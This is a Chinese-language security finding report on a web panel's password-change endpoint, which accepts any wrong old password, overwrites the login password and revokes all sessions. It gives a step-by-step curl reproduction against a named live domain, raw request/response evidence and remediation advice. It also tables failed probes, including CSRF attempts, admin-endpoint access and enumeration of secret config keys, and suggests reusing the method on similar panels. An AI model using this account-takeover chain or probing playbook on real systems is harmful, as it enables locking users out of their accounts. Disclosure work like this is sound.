# Tools Share 面板 PUT /api/account/profile 改密不校验 oldPassword（任意错误旧密码即真实覆写登录口令 + 改密吊销全部会话）

## 结论

后台面板的账号改密接口 `PUT /api/account/profile` 虽接收 `oldPassword` 字段，但**完全不校验其正确性**：

- 传任意非空错误旧密码 → `HTTP 200 {"c":0}`
- 新口令**真实生效**（可登录）
- 原口令**立即失效**
- 改密会**吊销该账号全部既有会话**（旧 `GMITM_token` 立刻 401）

即：任何持有会话 Cookie 的入口（XSS 读取、会话泄露、无 HttpOnly 的 `GMITM_token`、共用终端未锁屏、日志留存等）都能在不知道原口令的情况下，**永久覆写口令并踢掉受害者所有在线会话**——受害者既不能继续使用、也不知道新口令，账号被锁死或被攻击者独占。

另有两个加重语义：
1. 接口对失败一律返回 `c:0` 假成功，业务状态码不能作为判据，只能靠登录 oracle 验证。
2. 只传 `newPassword`（不带 `oldPassword`）时同样回 `c:0`，但**是静默空操作**（新口令登录失败、原口令仍可用）——说明"非空 oldPassword"才进入真实写库分支，但比较结果没被用于拦截。

## 前置条件

- 一个可登录的普通用户账号及其会话 Cookie：`GMITM_token=<JWT>|<b64>` **必须与** `GMITM_uname=<username>` 同时携带，且 `GMITM_uname` 要与 token 内的 uname 一致（缺失或不一致 → 401/Token 无效）。
- 注册零验证：`POST /api/account/register?ts=<13位毫秒>` 直接签发可用账号，10 秒即可自建，无需邮箱收信、无验证码。
- **`ts` 必须严格 13 位毫秒**：`$(date +%s%3N)` 在部分环境产出 16 位（纳秒），会得到 `{"c":2,"msg":"时间戳格式错误"}`；用 `$(( $(date +%s)*1000 + N ))` 或写死 13 位。
- 网络：`curl -sk --noproxy '*'` **直连**（走本机/平台代理会被 Cloudflare 边缘改写为 challenge 页或 502，是最常见假阴性）；带 `-k` 与桌面浏览器 UA。
- 业务错误也走 HTTP 200，判定一律读 body 的 `c` 字段。

## 复现步骤（六步，顺序不能省）

```bash
H=https://dash.<主域>; UA='<桌面 Chrome UA>'
U="probe$(date +%s)"; P='Abcd1234'; N='Takeover99'
J='Content-Type: application/json'

# 0) 自建账号 + 注册即拿会话（响应 Set-Cookie 里的 |<b64> 后缀必须原样保留）
TS=1794371875123   # 严格 13 位毫秒，勿用 $(date +%s%3N)
curl -sk --noproxy '*' -A "$UA" -c cj.txt -D- -X POST "$H/api/account/register?ts=$TS" \
  -H "$J" -d "{\"username\":\"$U\",\"password\":\"$P\",\"email\":\"$U@example.org\"}"
# 期望 200 {"c":0,"data":{"token":"<JWT>|<b64>","username":"...","permissions":["chat.free","user"]}}
# Cookie: GMITM_token=<JWT>|<b64>; GMITM_uname=<username>   （无 HttpOnly / 无 SameSite，Domain=.主域）

# 1) 基线：确认原口令当前可登录（不问这一步，后面无法证明"原口令失效"）
curl -sk --noproxy '*' -A "$UA" "$H/api/account/login?username=$U&password=$P&ts=$(( $(date +%s)*1000 + 1 ))"
# 期望 200 {"c":0,"data":{"token":"..."}}

# 2) 核心：用完全错误的旧密码改密
curl -sk --noproxy '*' -A "$UA" -X PUT "$H/api/account/profile" \
  -H 'Cookie: GMITM_token=<JWT>|<b64>; GMITM_uname='"$U" -H "$J" \
  --data-binary '{"oldPassword":"ThisIsDefinitelyWrong_9x8y7z","newPassword":"'$N'"}'
# 期望（命中）：HTTP 200 {"c":0}      ← 错误旧密码被接受

# 3) 正向 oracle：新口令可登录
curl -sk --noproxy '*' -A "$UA" "$H/api/account/login?username=$U&password=$N&ts=$(( $(date +%s)*1000 + 2 ))"
# 期望 200 {"c":0,"data":{"token":"..."}}   ← 真实改密生效

# 4) 反向 oracle：原口令已失效
curl -sk --noproxy '*' -A "$UA" "$H/api/account/login?username=$U&password=$P&ts=$(( $(date +%s)*1000 + 3 ))"
# 期望 200 {"c":500,"msg":"用户名或密码错误"}   ← 确认是覆写而非空操作

# 5) 会话吊销 oracle：改密前的旧 token 是否还活着（本条的影响升级关键）
curl -sk --noproxy '*' -A "$UA" -H 'Cookie: GMITM_token=<改密前旧 JWT>|<b64>; GMITM_uname='"$U" \
  "$H/api/balance/status?wallet=Main"
# 命中（实测）：{"c":401,"msg":"Token 无效或过期 请重新登录 code 1"}  ← 全部既有会话被吊销

# 6) 必做阴性对照（排除"接口只是假成功"的替代解释）
curl -sk --noproxy '*' -A "$UA" -X PUT "$H/api/account/profile" \
  -H 'Cookie: GMITM_token=<JWT>|<b64>; GMITM_uname='"$U" -H "$J" \
  --data-binary '{"newPassword":"Zzz99999"}'
# 实测：同样 200 {"c":0}，但 Zzz99999 登录失败、原口令仍可用 → 静默空操作
# 含义：不带 oldPassword 不进入写库分支；带非空 oldPassword 进入写库分支但比较结果不拦截
```

## 判据（五条必须同时成立）

| # | 判据 | 观测 |
|---|---|---|
| a | 错误旧密码被接受 | `PUT /api/account/profile` → HTTP 200 `{"c":0}` |
| b | 新口令真实可用 | `GET /api/account/login` 用新口令 → `c:0` + 新 token |
| c | 原口令立即失效 | 同接口用原口令 → `c:500 用户名或密码错误` |
| d | 既有会话被吊销 | 改密前保存的旧 Cookie 打业务接口 → `c:401 Token 无效或过期 请重新登录 code 1` |
| e | 排除假成功 | 只传 `newPassword`（无 `oldPassword`）→ `c:0` 但两个 oracle 都不变（空操作） |

只有 a+b+c（以及可选的 d）同时成立、且 e 显示差异，才能判定"旧密码校验缺失且写库真实发生"。**不要用 `c:0` 单独下结论**——该接口失败也回 `c:0`。

## 边界证伪（这些方向已验证不成立，别重复投入）

| 尝试 | 请求 | 结果 | 结论 |
|---|---|---|---|
| 跨用户改密（username 定位） | A 的 Cookie + `{"username":"<B>","oldPassword":"WrongPass1","newPassword":"CrossHack2"}` | `{"c":0}` 假成功；B 用 CrossHack2 登录 500、B 原口令仍可用；A 用 CrossHack2 登录成功 | **不成立**：接口只认会话内 uname，body 的 username 不参与定位 |
| 跨用户改密（email 定位） | A 的 Cookie + `{"email":"<B 的邮箱>",...}` | 同上，实际改的是 A 自己 | **不成立** |
| 权限边界提升 / mass assignment | PUT profile 注入 `{"roles":["admin"],"permissions":["admin"],"role":"admin","vip":true,"level":9}` | `{"c":0}`，重新登录解 JWT payload 仍为 `permissions:["chat.free","user"]` | **不成立**，无 mass-assignment |
| 注册接口权限注入 | POST /api/account/register + roles/permissions/role | 200 但 JWT permissions 仍 `["chat.free","user"]` | **不成立** |
| CSRF 形态改密 | `POST /api/account/profile` + `Origin: https://evil.example` + `Sec-Fetch-Site: cross-site` + form-urlencoded；以及 `POST ...?_method=PUT` | 均 `{"c":404,"msg":"not found"}` | **不成立**：只认 PUT，非简单请求被 CORS 预检挡住 |
| 垂直越权 / 后台 | 普通用户 token 打 `/api/account/admin/users`、`/api/account/admin/userRoles`、`/api/invite/admin/withdrawList`、`/api/subscription/admin/all`、`/api/auditing/admin/users`、`/api/auditing/admin/usage/one`、`/api/notice/admin/all` | 全部 `{"c":403,"msg":"权限不足"}`（无 token 时 401） | **不成立** |
| 从配置接口取密钥/DB 凭据 | `GET /api/config/kv` 枚举 40+ key | 仅 Invite/RoleLimit/SystemConfig 命中 `c:0`；`JwtPrivateKey`/`RsaPrivateKey`/`SecretKey`/`AdminPassword`/`Db`/`DbConfig`/`DataSource`/`StripeKey`/`StripeSecret`/`Smtp`/`MailConfig`/`TurnstileKey`/`ApiKey` 一律 `{"c":500,"msg":"No enum constant generator.db.ext.ConfigTypeEnum.<key>"}` | **不成立**：白名单不含密钥类，拿不到 DB 凭据或 JWT 签名密钥 |

## 影响与定界

- 影响：持任意有效会话即可在不知原口令的情况下永久改写账号口令，且吊销受害者的全部既有会话，把受害者锁在门外（账号锁死/攻击者独占）；改密无邮件通知、无二次验证、无旧口令门槛、不可被受害者自救。
- 触发面：该面板的 `GMITM_token` / `GMITM_uname` 均**非 HttpOnly、无 SameSite**（`Domain=.cbshs.com`），任何同源脚本或会话泄露面都直接升级为账号接管；登录接口 `GET /api/account/login` 的口令走 URL query（进访问日志/浏览器历史/Referer），进一步扩大了会话/口令获取面。
- 定级 **high**：完整账号接管闭环（会话 → 口令覆写 → 踢线独占）。降低项：仍需先拿到一个有效会话，不构成无凭据直达；若受害者是管理员，则同时是后台管理权限沦陷路径。
- 定界：本次验证只操作本轮自建的一次性账号，未触碰任何真实/他人账号。
- 类似语义可复用于同族 Java Spring 面板：`PUT /api/account/profile`、`POST /api/account/changePassword` 等"带 oldPassword 字段"的接口，一律用"错误旧密码 + 新旧口令双 oracle + 旧会话存活复核"四步判定，不要相信接口自身的成功回显。

## 修复口径

- 服务端必须取当前登录用户的密码哈希，对 `oldPassword` 做真实比对，不匹配直接返回明确错误码（不要 `c:0`）。
- 改密成功后吊销其他会话/刷新 token，并下发邮件或站内通知。
- 统一业务错误语义：失败不要回 `c:0`，否则前端与监控都无法区分成功与失败。

## 本次验证的原始证据（finding#1834，2026-11-11 04:37–04:46 UTC）

```text
① 注册拿会话（零验证码/零邮箱验证）
POST https://dash.cbshs.com/api/account/register?ts=1794371875123
{"username":"kwv1794371875123","password":"Init9Pass!","email":"kwv1794371875123@mailinator.com"}
→ HTTP/2 200 {"c":0,"data":{"username":"kwv1794371875123","roles":["chat.free","user"]}}
  Set-Cookie: GMITM_token=<RS256 JWT>|MzMx; Domain=.cbshs.com; Path=/; Secure   ← 无 HttpOnly / 无 SameSite
  Set-Cookie: GMITM_uname=kwv1794371875123; Domain=.cbshs.com; Path=/; Secure

② 主判据：完全错误的旧密码被接受
PUT https://dash.cbshs.com/api/account/profile
Cookie: GMITM_token=<JWT>|MzMx; GMITM_uname=kwv1794371875123
{"oldPassword":"WRONG_old_9x8y7z","newPassword":"KwvTakeover77"}
→ HTTP/2 200 {"c":0}

③ 新口令可登录
GET /api/account/login?username=kwv1794371875123&password=KwvTakeover77&ts=1794371891000
→ {"c":0,"data":{"token":"<JWT>","username":"kwv1794371875123"}}

④ 原口令立即失效（证伪条件未出现）
GET /api/account/login?username=kwv1794371875123&password=Init9Pass!&ts=1794371892000
→ {"c":500,"msg":"用户名或密码错误"}

⑤ 改密吊销全部既有会话（影响升级关键）
PUT /api/account/profile  (Cookie: B 的 token; GMITM_uname=kwvb1794371928777)
{"oldPassword":"TotallyWrong_zz","newPassword":"OwnedB12345"} → {"c":0}
GET /api/balance/status?wallet=Main （带 B 的旧 Cookie）
→ {"c":401,"msg":"Token 无效或过期 请重新登录 code 1"}
新口令登录 B → {"c":0,"data":{"token":"<JWT>"}}；B 原口令 Victim9Pass → {"c":500,"msg":"用户名或密码错误"}
```

> 环境说明：全部请求由执行机 `curl 8.18.0 -sk --noproxy '*'` 直连 Cloudflare 边缘完成，未经平台流量代理采集，故无 traffic_refs，以上请求-响应原文即为可复现证据。